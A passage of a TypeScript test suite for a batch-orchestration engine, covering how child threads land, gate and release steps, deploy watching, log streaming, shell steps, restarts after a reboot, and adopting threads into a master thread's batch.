  })

  it('a publish running at the restart whose version this host now runs passed: the Mac restarted into its own release', async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' }, version: '1.0.9', steps: [{ id: 'publish', status: 'running', detail: 'v1.0.9 on this Mac', at: 1, log: [] }], landed: ['a'] })
    )
    const b = w.make({ version: '1.0.9' })
    await b.resumeAfterBoot()
    expect(steps(b.get('m')).publish).toEqual(['passed', 'v1.0.9 published; this host restarted into it'])
    expect(w.reports[0]).toMatchObject({ status: 'done', text: expect.stringContaining('restarted into it') })
  })

  it('the deploy follower waits for a box it cannot reach and closes on the push that follows', async () => {
    const w = world()
    const reachable = { value: true }
    const b = w.make({
      deploy: {
        deploy: w.deploy.deploy,
        subscribe: w.deploy.subscribe,
        status: async () => {
          if (!reachable.value) throw new Error('the box is not connected')
          return w.deploy.status()
        }
      }
    })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    reachable.value = false
    const review = b.review('m')
    await flush()
    expect(b.get('m').steps[3].log).toContain('== waiting for the box: the box is not connected')
    expect(steps(b.get('m')).deploy[0]).toBe('running')
    w.deploy.exit(0)
    await review
    await flush()
    expect(steps(b.get('m')).deploy[0]).toBe('passed')
  })
})

describe('Batches: the push and the log', () => {
  it('log lines coalesce into at most one push per interval, the trailing one carrying the rest; the log keeps 200 lines', async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) => (o.step === 'gate' ? { log: Array.from({ length: 260 }, (_, i) => `line ${i}`).join('\n') } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const before = w.pushes.length
    await b.review('m')
    // Everything above ran at one instant: one push went out, the rest wait for the trailing timer.
    expect(w.pushes.length - before).toBeLessThanOrEqual(2)
    b.flush()
    const last = w.pushes.at(-1)!
    expect(last.steps[1].log).toHaveLength(200)
    expect(last.steps[1].log[0]).toBe('line 60')
    expect(last.steps[1].log.at(-1)).toBe('line 259')
    // Persisted with the push.
    expect(JSON.parse(w.store.getSetting('batch:m')!).steps[1].log).toHaveLength(200)
  })

  it("the push carries each step's log as the lines since the last push, numbered from the step's start; batch.get stays whole", async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) => (o.step === 'gate' ? { log: Array.from({ length: 12 }, (_, i) => `line ${i}`).join('\n') } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    b.flush()
    // A client folding the deltas in order holds exactly the step's log.
    const gate = w.deltas.map((d) => d.steps.find((s) => s.id === 'gate')!).filter((s) => s.startedAt !== undefined)
    let held: string[] = []
    for (const step of gate) {
      expect(step.log.from).toBe(held.length)
      held = [...held, ...step.log.lines]
    }
    const whole = b.get('m').steps.find((s) => s.id === 'gate')!
    expect(held).toEqual(whole.log)
    expect(whole.logCount).toBe(12)
    expect(gate.at(-1)!.logCount).toBe(12)
    // Nothing new since: the next push sends no lines, from the count.
    w.tick(300)
    b.setRules('m', { summary: 'again' })
    const quiet = w.deltas.at(-1)!.steps.find((s) => s.id === 'gate')!
    expect(quiet.log).toEqual({ from: 12, lines: [] })
    // handleBatch's batch.get answers the whole log, never a delta.
    const got = (await handleBatch({ id: '1', method: 'batch.get', params: { masterId: 'm' } }, b, w.registry)) as { result: BatchState }
    expect(got.result.steps.find((s) => s.id === 'gate')!.log).toHaveLength(12)
  })

  it('past the 200 kept lines a push starts where the kept log starts, so a client behind it asks for the whole state', async () => {
    const w = world()
    const b = w.make()
    w.setOutcome((o) => (o.step === 'gate' ? { log: Array.from({ length: 260 }, (_, i) => `line ${i}`).join('\n') } : {}))
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    b.flush()
    const gate = w.deltas.map((d) => d.steps.find((s) => s.id === 'gate')!).filter((s) => s.log.lines.length)
    const last = gate.at(-1)!
    expect(last.logCount).toBe(260)
    expect(last.log.from).toBe(60)
    expect(last.log.lines[0]).toBe('line 60')
    expect(last.log.from + last.log.lines.length).toBe(260)
  })

  it('a push goes out at once when the last one is old enough', () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    expect(w.pushes).toHaveLength(1)
    w.tick(300)
    b.setRules('m', { steps: [S.land, S.release] })
    expect(w.pushes).toHaveLength(2)
  })
})

/** batch_gate's answer at once, then its outcome: the <batch-report> it tells the master. */
async function gateAndReport(w: ReturnType<typeof world>, b: Batches, args: { notes?: string; release?: boolean } = {}) {
  const n = w.reports.length
  const answer = await b.gate(w.sessions.get('m')!, args)
  for (let i = 0; i < 50 && w.reports.length === n; i++) await new Promise((r) => setImmediate(r))
  const r = w.reports.slice(n).at(-1)
  return { answer, to: r?.to, status: r?.status, text: r?.text.replace(/^<batch-report>\nbatch_gate: |\n<\/batch-report>$/g, '') }
}

describe('Batches: batch_gate', () => {
  it('refused off the master or before anything landed', async () => {
    const w = world({ master: 'z' })
    const b = w.make()
    expect(await b.gate(w.sessions.get('m')!)).toMatch(/^refused: batch_gate is for a master thread/)
    const w2 = world()
    const b2 = w2.make()
    expect(await b2.gate(w2.sessions.get('m')!)).toBe('refused: nothing has landed yet; children land through merge_branch first')
    const w3 = world({ branch: 'feature' })
    const b3 = w3.make()
    b3.landed(w3.landed('a'))
    expect(await b3.gate(w3.sessions.get('m')!)).toBe('refused: the project checkout at /repo is on feature, not master')
  })

  it('the gate streams its lines, then the release tags and pushes; the rest are left out', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a', 'feat-a', ['a: one', 'a: two']))
    const out = await gateAndReport(w, b)
    expect(out.answer).toBe('Started: Gate starting, then the release. You are told how it ends by a <batch-report>; end your turn now, do not wait or poll.')
    expect(out).toMatchObject({ to: 'm', status: 'done', text: 'passed on c0ffee0000 in 1m 12s, release-277 tagged' })
    expect(w.runs.map((r) => [r.step, r.cwd, r.branch, r.push ?? false, r.notes])).toEqual([
      ['gate', '/repo', 'master', false, undefined],
      ['release', '/repo', 'master', true, 'T m; a: one; a: two']
    ])
    const state = b.get('m')
    expect(steps(state)).toMatchObject({ land: ['passed', '1 of 2 landed, 1 left out'], gate: ['passed', 'passed in 1m 12s'], release: ['passed', 'release-277 tagged'] })
    expect(w.rows.m.filter((e) => e.type === 'notice').map((e) => (e as { message: string }).message)).toEqual(['Gate passed on master', 'Release passed on master'])
  })

  it('a red gate fails the step and tags nothing; release false runs the gate alone; one at a time', async () => {
    const w = world()
    const b = w.make()
    b.landed(w.landed('a'))
    w.setOutcome((o) => (o.step === 'gate' ? { ok: false, log: '✓ typecheck 12s passed\n✗ vitest 40s failed\nFAIL x.test.ts' } : {}))
    const red = await gateAndReport(w, b)
    expect(red.answer).toMatch(/^Started: Gate starting/)
    expect(red.status).toBe('failed')
    expect(red.text).toMatch(/^FAILED on c0ffee0000 at vitest in 1m 12s; nothing was tagged\.\n\n.*FAIL x\.test\.ts\n\nFix it on a child branch/s)
    expect(steps(b.get('m')).gate).toEqual(['failed', 'vitest: x.test.ts'])
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    w.setOutcome(() => ({}))
    const alone = await gateAndReport(w, b, { release: false })
    expect(alone.answer).toBe('Started: Gate starting. You are told how it ends by a <batch-report>; end your turn now, do not wait or poll.')
    expect(alone).toMatchObject({ status: 'done', text: 'passed on c0ffee0000 in 1m 12s. Release left for later (release: false).' })
    expect(steps(b.get('m')).release).toEqual(['pending', ''])
    const slow = world()
    // A gate held open until released: the master's turn is long over by then.
    const started: string[] = []
    let finish = (): void => {}
    const held = new Promise<void>((r) => (finish = r))
    const sb = slow.make({
      runGate: async (o) => {
        started.push(o.step)
        if (o.step === 'gate') await held
        return { ok: true, log: o.step === 'gate' ? '✓ ok' : 'released v1 (tag release-1, package.json 1.0.1)', ms: 1000, exitCode: 0 }
      }
    })
    sb.landed(slow.landed('a'))
    expect(await sb.gate(slow.sessions.get('m')!)).toBe('Started: Gate starting, then the release. You are told how it ends by a <batch-report>; end your turn now, do not wait or poll.')
    await new Promise((r) => setImmediate(r))
    slow.tick(65_000)
    expect(await sb.gate(slow.sessions.get('m')!)).toBe('Already running, nothing new started: Gate running, 1m 05s so far. The <batch-report> comes when it ends; end your turn.')
    expect(started).toEqual(['gate'])
    expect(slow.reports).toEqual([])
    expect(sb.open('m')).toBe(true)
    finish()
    for (let i = 0; i < 50 && slow.reports.length === 0; i++) await new Promise((r) => setImmediate(r))
    expect(started).toEqual(['gate', 'release'])
    expect(slow.reports).toEqual([{ to: 'm', status: 'done', text: '<batch-report>\nbatch_gate: passed on c0ffee0000 in 1s, release-1 tagged\n</batch-report>' }])
  })

  it('a child that settles while batch_gate holds the batch: the end runs once the gate is done', async () => {
    const w = world()
    let finish = (): void => {}
    const held = new Promise<void>((r) => (finish = r))
    const started: string[] = []
    const b = w.make({
      runGate: async (o) => {
        started.push(o.step)
        if (started.length === 1) await held
        return { ok: true, log: o.step === 'gate' ? '✓ ok' : 'released v1 (tag release-1, package.json 1.0.1)', ms: 1000, exitCode: 0 }
      }
    })
    b.attach()
    b.landed(w.landed('a'))
    await b.gate(w.sessions.get('m')!)
    w.set('b', { status: 'idle' })
    await flush()
    expect(started).toEqual(['gate'])
    finish()
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    expect(started).toEqual(['gate', 'release', 'gate', 'release'])
    expect(w.reports.map((r) => r.text.split('\n')[1].slice(0, 20))).toEqual(['batch_gate: passed o', 'The batch is done: 1'])
  })

  it('a landing run inside batch_gate does not release it: a second call still answers the first one', async () => {
    const w = world()
    let letRelease = (): void => {}
    const releaseHeld = new Promise<void>((r) => (letRelease = r))
    const b = w.make({
      shell: sh,
      runGate: async (o) => {
        if (o.step === 'release') await releaseHeld
        return { ok: true, log: o.step === 'gate' ? '✓ ok' : 'released v1 (tag release-1, package.json 1.0.1)', ms: 1000, exitCode: 0 }
      }
    })
    b.setRules('m', { steps: [S.land, S.gate, S.release, shell('hook', 'true', { when: 'each-landing' })] })
    b.landed(w.landed('a'))
    await until(() => steps(b.get('m')).hook?.[0] === 'passed')
    await b.gate(w.sessions.get('m')!)
    b.landed(w.landed('b'))
    // The landing's own step waits its turn behind the release (the gate and its release are one turn at the queue).
    await until(() => steps(b.get('m')).release?.[0] === 'running', 3000)
    expect(await b.gate(w.sessions.get('m')!)).toMatch(/^Already running, nothing new started: Release/)
    letRelease()
    await until(() => w.reports.some((r) => r.text.includes('batch_gate: passed')))
    await until(() => !!steps(b.get('m')).hook?.[1]?.startsWith('passed'), 3000)
  })

  it("helpers: releaseReach reads release.ts's line for its own tag, the box's after it, and nothing from an older release.ts", () => {
    const last = 'released v477 (tag release-477, package.json 1.0.477) — publish it with: bun run release:publish'
    expect(releaseReach(`release-477: a quick update for the Mac on 1.0.476 (Restart to update)\n${last}`)).toBe('release-477: a quick update for the Mac on 1.0.476 (Restart to update)')
    expect(releaseReach(`release-477: needs a full release (Publish): bun.lock changed\nthe box runs 1.0.473: Update it for the host half\n${last}`)).toBe(
      'release-477: needs a full release (Publish): bun.lock changed; the box runs 1.0.473: Update it for the host half'
    )
    // Another tag's line is not this release's; an older release.ts said only its last line.
    expect(releaseReach(`release-476: a quick update for the Mac on 1.0.475 (Restart to update)\n${last}`)).toBeNull()
    expect(releaseReach(last)).toBeNull()
    expect(releaseReach('nothing to release since release-476')).toBeNull()
  })

  it("helpers: releaseTag reads release.ts's own last line, never a file the line before it names", () => {
    const log = ['release-478: needs a full release (Publish): resources/tag release-469.png changed', 'released v478 (tag release-478, package.json 1.0.478) — publish it with: bun run release:publish'].join('\n')
    expect(releaseTag(log)).toBe('release-478')
    expect(releaseOutcome(log)).toEqual({ tag: 'release-478', fresh: true })
    expect(releaseReach(log)).toBe('release-478: needs a full release (Publish): resources/tag release-469.png changed')
    const odd = ['release-478: needs a full release (Publish): resources/nothing to release since release-469.png changed', log.split('\n')[1]].join('\n')
    expect(releaseOutcome(odd)).toEqual({ tag: 'release-478', fresh: true })
  })

  it('helpers: releaseTag', () => {
    expect(releaseTag('released v277 (tag release-277, package.json 1.0.277) — publish it with: bun run release:publish')).toBe('release-277')
    expect(releaseTag('nothing')).toBeNull()
  })
})

describe("a batch report's playbook pointer", () => {
  it('points a failed or blocked report at trouble unless it names its chapter, and a done one at none', () => {
    expect(withPointer('failed', 'The step FAILED.')).toBe('The step FAILED. (playbook: trouble)')
    expect(withPointer('blocked', 'A thread stopped.')).toBe('A thread stopped. (playbook: trouble)')
    expect(withPointer('blocked', 'Out of reach. (playbook: computers)')).toBe('Out of reach. (playbook: computers)')
    expect(withPointer('done', 'The box deploy of master passed in 0s.')).toBe('The box deploy of master passed in 0s.')
  })
})

describe('Batches: deploy_watch', () => {
  it('refused off a master; no deploy running says the last outcome', async () => {
    const w = world({ master: 'z' })
    expect(await w.make().deployWatchTool(w.sessions.get('m')!)).toMatch(/^refused: deploy_watch is for a master thread/)
    const w2 = world()
    const b2 = w2.make()
    expect(await b2.deployWatchTool(w2.sessions.get('m')!)).toBe('No deploy is running; the box runs 1.0.1.')
    w2.deploy.set({ phase: 'done', target: 'master', exit: 2, finishedAt: 1000 - 120_000 })
    expect(await b2.deployWatchTool(w2.sessions.get('m')!)).toBe('No deploy is running. The last, of master, FAILED (exit 2), 2m 00s ago; the box runs 1.0.1.')
    expect(await w2.make({ deploy: undefined }).deployWatchTool(w2.sessions.get('m')!)).toMatch(/^refused: this host has no deploy trigger/)
    expect(w2.reports).toEqual([])
  })

  it('answers at once while a deploy runs; a second call answers the same; the end is one report, passed or failed with the last line', async () => {
    const w = world()
    const b = w.make()
    await w.deploy.deploy('master')
    expect(await b.deployWatchTool(w.sessions.get('m')!)).toBe('The deploy of master is pending. You are told how it ends by a <batch-report>; end your turn, do not poll host.deployStatus.')
    w.deploy.line('== stage build')
    expect(await b.deployWatchTool(w.sessions.get('m')!)).toMatch(/^Already watching: the deploy of master is running/)
    expect(w.reports).toEqual([])
    w.deploy.line('== stage restart')
    w.deploy.exit(0)
    expect(w.reports).toEqual([{ to: 'm', status: 'done', text: '<batch-report>\nThe box deploy of master passed in 0s.\n</batch-report>' }])
    // Watched once: a later deploy tells nothing until asked again.
    await w.deploy.deploy('v1.0.2')
    w.deploy.exit(1)
    expect(w.reports).toHaveLength(1)
    await w.deploy.deploy('v1.0.3')
    await b.deployWatchTool(w.sessions.get('m')!)
    w.deploy.line('error: npm ci failed')
    w.deploy.exit(1)
    expect(w.reports.at(-1)).toEqual({ to: 'm', status: 'failed', text: '<batch-report>\nThe box deploy of v1.0.3 FAILED (exit 1) in 0s: error: npm ci failed. (playbook: trouble)\n</batch-report>' })
  })

  it('the watch is kept on the row: after the restart the deploy makes, the exit file closes it', async () => {
    const w = world()
    const b = w.make()
    await w.deploy.deploy('master', 'D1')
    await b.deployWatchTool(w.sessions.get('m')!)
    // The service restarts: a new engine reads the row, the runner already wrote its exit.
    w.deploy.set({ phase: 'done', exit: 0, finishedAt: 61_001 })
    const after = w.make()
    await after.resumeAfterBoot()
    await new Promise((r) => setImmediate(r))
    expect(w.reports).toEqual([{ to: 'm', status: 'done', text: '<batch-report>\nThe box deploy of master passed in 1m01s.\n</batch-report>' }])
    expect(JSON.parse(w.store.getSetting('batch:m')!).deployWatch).toBeNull()
  })
})

describe('Batches: shell steps', () => {
  it('run in the order written among the built-in kinds, through the shell in the cwd given, their lines in the log; the done line names each', async () => {
    const w = world()
    const b = w.make({ shell: sh })
    b.setRules('m', { steps: [S.land, shell('build', 'echo building; pwd', { cwd: '/tmp' }), S.gate, shell('smoke', 'echo smoke ok; echo warn >&2', { name: 'Smoke test' })] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    const state = b.get('m')
    expect(state.steps.map((s) => [s.id, s.status])).toEqual([
      ['land', 'passed'],
      ['build', 'passed'],
      ['gate', 'passed'],
      ['smoke', 'passed']
    ])
    // pwd prints the real path: /private/tmp on macOS, /tmp on Linux.
    expect(state.steps[1].log).toEqual(['$ echo building; pwd', 'building', realpathSync('/tmp'), '== Build passed in 0s'])
    expect(state.steps[3].log.slice(0, 1)).toEqual(['$ echo smoke ok; echo warn >&2'])
    expect(state.steps[3].log.slice(1, 3).sort()).toEqual(['smoke ok', 'warn'])
    expect(state.steps[1].startedAt).toBe(1000)
    expect(state.steps[1].endedAt).toBe(1000)
    // The gate ran between the two shell steps.
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(w.reports.at(-1)?.text).toContain('The batch is done: 1 of 2 landed, 1 left out, Build passed in 0s, gate passed in 1m 12s, Smoke test passed in 0s.')
    expect(b.open('m')).toBe(false)
    // A step without a cwd runs in the project checkout; a missing directory is the step's failure.
    const w2 = world()
    const seen: { run: string; cwd: string }[] = []
    const b2 = w2.make({
      shell: (run, cwd, onLine) => {
        seen.push({ run, cwd })
        return sh(run, cwd, onLine)
      }
    })
    b2.setRules('m', { steps: [S.land, shell('here', 'true', { cwd: null })] })
    w2.set('b', { status: 'idle' })
    b2.landed(w2.landed('a'))
    await b2.review('m')
    expect(seen).toEqual([{ run: 'true', cwd: '/repo' }])
    expect(steps(b2.get('m')).here[0]).toBe('failed')
    expect(b2.get('m').steps[1].log.some((l) => /ENOENT/.test(l))).toBe(true)
  })

  it('a non-zero exit fails the step with the exit and the last line, tells the master, and runs nothing after', async () => {
    const w = world()
    const b = w.make({ shell: sh })
    b.setRules('m', { steps: [S.land, shell('build', 'echo compiling; echo "error: boom" >&2; exit 3'), S.gate] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '1 of 2 landed, 1 left out'], build: ['failed', 'exit 3 after 0s, error: boom'], gate: ['pending', ''] })
    expect(w.runs).toHaveLength(0)
    expect(w.reports.map((r) => r.status)).toEqual(['failed'])
    expect(w.reports[0].text).toContain('The batch\'s step "Build" FAILED: exit 3 after 0s, error: boom')
    expect(w.reports[0].text).toContain('error: boom')
    expect(b.get('m').finishedAt).toBeNull()
  })

  it('stopStep kills a running shell step, which fails as stopped; a step not running cannot be stopped', async () => {
    const w = world()
    const b = w.make({ shell: sh })
    b.setRules('m', { steps: [S.land, shell('slow', 'echo started; sleep 30; echo never'), S.gate] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const review = b.review('m')
    await until(() => b.get('m').steps[1].log.includes('started'))
    expect(steps(b.get('m')).slow).toEqual(['running', 'running'])
    expect(await b.stopStep('m', 'gate')).toEqual({ stopped: false })
    expect(await b.stopStep('m', 'nope')).toEqual({ stopped: false })
    expect(await b.stopStep('m', 'slow')).toEqual({ stopped: true })
    await review
    expect(steps(b.get('m')).slow).toEqual(['failed', 'stopped after 0s'])
    expect(steps(b.get('m')).gate).toEqual(['pending', ''])
    expect(w.reports[0].text).toContain('"Slow" FAILED: stopped after 0s')
  })

  it('an each-landing step runs after every landing and keeps its last outcome at the end; a red one tells the master and never blocks the end', async () => {
    const w = world()
    const b = w.make({ shell: sh })
    const log: string[] = []
    const counting: BatchesDeps['shell'] = (run, cwd, onLine) => {
      log.push(run)
      return sh(run, cwd, onLine)
    }
    const b2 = w.make({ shell: counting })
    void b
    b2.setRules('m', { steps: [S.land, shell('dev', 'echo deployed to dev', { name: 'Deploy to dev', when: 'each-landing' }), S.gate] })
    b2.landed(w.landed('a'))
    await until(() => steps(b2.get('m')).dev?.[0] === 'passed')
    expect(log).toEqual(['echo deployed to dev'])
    expect(b2.get('m').steps[1].log).toContain('deployed to dev')
    // The gate has not run: b is still queued.
    expect(w.runs).toHaveLength(0)
    w.set('b', { status: 'idle' })
    b2.landed(w.landed('b'))
    await until(() => log.length === 2)
    await until(() => b2.get('m').finishedAt !== null)
    // The end ran the gate and release, and left the each-landing step as it stood.
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(steps(b2.get('m'))).toEqual({ land: ['passed', '2 of 2 landed'], dev: ['passed', 'passed in 0s'], gate: ['passed', 'passed in 1m 12s'] })
    expect(w.reports.at(-1)?.text).toContain('The batch is done: 2 of 2 landed, Deploy to dev passed in 0s, gate passed in 1m 12s.')
    // A red each-landing step: the master hears, the end still comes.
    const w3 = world()
    const b3 = w3.make({ shell: sh })
    b3.setRules('m', { steps: [S.land, shell('dev', 'exit 2', { when: 'each-landing' }), S.gate] })
    w3.set('b', { status: 'idle' })
    b3.landed(w3.landed('a'))
    await until(() => w3.reports.length >= 2)
    expect(w3.reports.map((r) => r.status)).toEqual(['failed', 'done'])
    expect(w3.reports[0].text).toContain('"Dev" FAILED after a landing: exit 2 after 0s')
    expect(steps(b3.get('m')).gate[0]).toBe('passed')
  })

  it("the end never starts between two landings' each-landing steps: the second landing's steps are over before the gate begins", async () => {
    const w = world()
    const order: string[] = []
    // A step that takes a moment, so the second landing's run is still in line when the first ends.
    const slow: BatchesDeps['shell'] = (run) => ({
      done: new Promise((resolve) =>
        setTimeout(() => {
          order.push(run)
          resolve({ code: 0, signal: null })
        }, 2)
      ),
      stop: () => {}
    })
    const b = w.make({ shell: slow })
    b.setRules('m', { steps: [S.land, shell('dev', 'dev', { when: 'each-landing' }), shell('smoke', 'smoke', { when: 'each-landing' }), S.gate, S.release] })
    w.setOutcome((o) => {
      order.push(o.step)
      return {}
    })
    // The last two threads land back to back: the second's steps queue behind the first's.
    w.set('b', { status: 'idle' })
    expect(b.landingLeft('m')).toEqual([])
    // A thread that works toward a branch owes a run of those checks for each landing, and the engine says when
    // it last made one (0: not yet); a chat owes none.
    expect(b.owesChecks('m', { id: 'a', threadType: 'implementation' })).toBe(0)
    expect(b.owesChecks('m', { id: 'x', threadType: 'chat' })).toBeNull()
    expect(b.owesChecks('m', { id: 'x', threadType: 'implementation', scope: 'work' })).toBeNull()
    expect(b.owesChecks('m', { id: 'x', threadType: 'implementation', scope: 'work', opensRepo: true })).toBe(0)
    expect(b.owesChecks('none', { id: 'a', threadType: 'implementation' })).toBeNull()
    // Whoever follows the line hears each time it moves, with what is left then.
    const line: number[] = []
    b.onTimesMoved((masterId) => void (masterId === 'm' && line.push(b.landingLeft('m').length)))
    b.landed(w.landed('a'))
    b.landed(w.landed('b'))
    // Once landed the answer is when: the checks are owed again if it works in a later turn.
    expect(b.owesChecks('m', { id: 'a', threadType: 'implementation' })).toBeGreaterThan(0)
    expect(b.owesChecks('m', { id: 'a', threadType: 'implementation' })).toBeLessThanOrEqual(Date.now())
    // Each run that joined was told, with its checks still to start.
    expect(line.filter((left) => left > 0)).toEqual([2, 4])
    // What is still to start, as the expected times count it: both runs' checks from the moment each joins the
    // line, though a check of the second run will say Passed from the first until it runs again.
    expect(b.landingLeft('m')).toEqual(['dev', 'smoke', 'dev', 'smoke'])
    await until(() => b.get('m').finishedAt !== null)
    expect(b.landingLeft('m')).toEqual([])
    // Each check that began or ended, and each run that ended, was told, down to nothing; a check that begins is
    // told with itself off the list, so it is never neither still to start nor running.
    const after = line.slice(line.indexOf(4) + 1)
    expect(after.every((left, i) => i === 0 || left <= after[i - 1])).toBe(true)
    expect(after[0]).toBe(3)
    expect(after.at(-1)).toBe(0)
    await flush()
    expect(order).toEqual(['dev', 'smoke', 'dev', 'smoke', 'gate', 'release'])
    expect(b.open('m')).toBe(false)
  })

  it('a landing with no project to run its steps in holds nothing: the end still runs', async () => {
    const w = world()
    w.registry.getProject = () => null as never
    const b = w.make({ shell: sh })
    b.setRules('m', { steps: [S.land, shell('dev', 'true', { when: 'each-landing' })] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    await flush()
    await flush()
    // The each-landing run found no checkout and let go of the batch: nothing is left holding it.
    w.registry.getProject = () => ({ id: 'p1', workspaceId: 'w1', name: 'p', mode: 'local', branch: 'master', cwd: '/repo', archived: false, createdAt: 1 })
    b.schedule('m')
    await until(() => b.get('m').finishedAt !== null)
    expect(steps(b.get('m')).land[0]).toBe('passed')
  })

  it('a shell step running at a restart is failed as such, and the master told', async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({ masterId: 'm', rules: { land: 'as-they-finish', steps: [S.land, shell('build', 'make'), S.gate], then: 'notify' }, steps: [{ id: 'build', status: 'running', detail: 'running', at: 1, log: ['$ make'] }], landed: ['a'] })
    )
    const b = w.make({ shell: sh })
    await b.resumeAfterBoot()
    expect(steps(b.get('m')).build).toEqual(['failed', 'the host restarted during the step'])
    expect(w.reports[0]).toMatchObject({ status: 'failed', text: expect.stringContaining('"Build" was running when this host restarted') })
  })

  it("R15-S5: two rows saved before each landing kept its own list, read at one boot: each batch runs its own command before its end, though the other's waits", async () => {
    const w = world({ children: [meta('m'), meta('n'), meta('a', { masterId: 'm', status: 'idle' }), meta('b', { masterId: 'n', status: 'idle' })] })
    w.sessions.set('n', { ...w.sessions.get('n')!, isMaster: true })
    const row = (id: string, child: string, cmd: string, cwd: string) =>
      JSON.stringify({
        masterId: id,
        rules: { land: 'as-they-finish', steps: [S.land, shell(cmd, cmd, { when: 'each-landing', cwd }), S.gate], then: 'notify' },
        steps: [
          { id: 'land', status: 'passed', detail: '1 of 1 landed', at: 1, log: [] },
          { id: cmd, status: 'pending', detail: '', at: null, log: [] },
          { id: 'gate', status: 'pending', detail: '', at: null, log: [] }
        ],
        landed: [child],
        armed: true,
        ranChildren: [child],
        landingOwed: [cmd]
      })
    w.store.setSetting('batch:m', row('m', 'a', 'one', mkdtempSync(join(tmpdir(), 'tc-r15s5-m-'))))
    w.store.setSetting('batch:n', row('n', 'b', 'two', mkdtempSync(join(tmpdir(), 'tc-r15s5-n-'))))
    const ran: string[] = []
    let endOne!: () => void
    const b = w.make({
      shell: (cmd: string) => (ran.push(cmd), { done: cmd === 'one' ? new Promise<{ code: number; signal: null }>((r) => (endOne = () => r({ code: 0, signal: null }))) : Promise.resolve({ code: 0, signal: null }), stop: () => {} })
    } as Partial<BatchesDeps>)
    await b.resumeAfterBoot()
    await until(() => ran.includes('one'))
    await b.review('n')
    // n's own list runs, though m's waits on its command.
    await until(() => ran.includes('two'))
    endOne()
    await until(() => b.get('m').finishedAt !== null && b.get('n').finishedAt !== null)
    expect([...ran].sort()).toEqual(['one', 'two'])
  })

  it("an each-landing step lost to a restart says when it runs again, and the end its run was holding runs by itself", async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, shell('dev', 'true', { name: 'Deploy to dev', when: 'each-landing' }), S.gate], then: 'notify' },
        steps: [
          { id: 'land', status: 'running', detail: '2 of 2 landed', at: 1, log: [] },
          { id: 'dev', status: 'running', detail: 'running', at: 1, log: ['$ true'] }
        ],
        landed: ['a', 'b'],
        armed: true,
        ranChildren: []
      })
    )
    const b = w.make({ shell: sh })
    await b.resumeAfterBoot()
    expect(steps(b.get('m')).dev).toEqual(['failed', 'the host restarted during the step'])
    expect(w.reports[0]).toMatchObject({ status: 'failed', text: expect.stringContaining('"Deploy to dev" was running when this host restarted, and that run is lost. It runs again after the next landing.') })
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    expect(steps(b.get('m')).dev[0]).toBe('failed')
  })
})

describe('Batches: adopt and archive', () => {
  it('adopt takes unarchived roots of no batch into the master\'s, setting startedBy when empty; refuses the rest, each with its why; pushes', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' }), meta('loose'), meta('started', { startedBy: 'chat' }), meta('n', { isMaster: true }), meta('sub', { parentId: 'loose' }), meta('gone', { archived: true }), meta('other', { masterId: 'n' })] })
    const b = w.make()
    const r = b.adopt('m', ['loose', 'started', 'a', 'm', 'n', 'sub', 'gone', 'other', 'nope', 'loose'])
    expect(r.adopted).toEqual(['loose', 'started', 'a'])
    expect(r.refused).toEqual([
      { sessionId: 'm', why: 'it is the master itself' },
      { sessionId: 'n', why: 'it is a master thread' },
      { sessionId: 'sub', why: 'it is a subagent' },
      { sessionId: 'gone', why: 'it is archived' },
      { sessionId: 'other', why: 'it is in the batch of n' },
      { sessionId: 'nope', why: 'unknown thread' }
    ])
    expect(w.sessions.get('loose')).toMatchObject({ masterId: 'm', startedBy: 'm' })
    expect(w.sessions.get('started')).toMatchObject({ masterId: 'm', startedBy: 'chat' })
    expect(r.state.pending).toEqual(['a', 'loose', 'started'])
    expect(w.pushes.at(-1)?.pending).toEqual(['a', 'loose', 'started'])
    // Off a master: everything refused.
    expect(b.adopt('loose', ['a']).refused).toEqual([{ sessionId: 'a', why: 'loose is not a master thread' }])
    // The tool's answer.
    expect(await b.adoptTool(w.sessions.get('m')!, { threadId: 'sub' })).toBe('refused: it is a subagent')
    expect(await b.adoptTool(w.sessions.get('loose')!, { threadId: 'a' })).toMatch(/^refused: adopt_thread is for a master thread/)
    w.sessions.set('fresh', meta('fresh', { title: 'Fresh one' }))
    expect(await b.adoptTool(w.sessions.get('m')!, { threadId: 'fresh' })).toBe('Adopted "Fresh one" (fresh) into your batch: its settles reach you from here, and it counts toward the batch\'s end.')
  })

  it('refuses a review seat to adopt, archive, move and restart elsewhere: only the host runs it', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' }), meta('rv-0123456789ab-1-0-1', { parentId: 'a' })] })
    const b = w.make()
    setSeatCheck((id) => id.startsWith('rv-'))
    try {
      const master = w.sessions.get('m')!
      const seat = 'rv-0123456789ab-1-0-1'
      expect(await b.adoptTool(master, { threadId: seat })).toBe(REVIEW_SEAT_REFUSAL)
      expect(await b.archiveTool(master, { threadIds: ['a', seat] })).toBe(REVIEW_SEAT_REFUSAL)
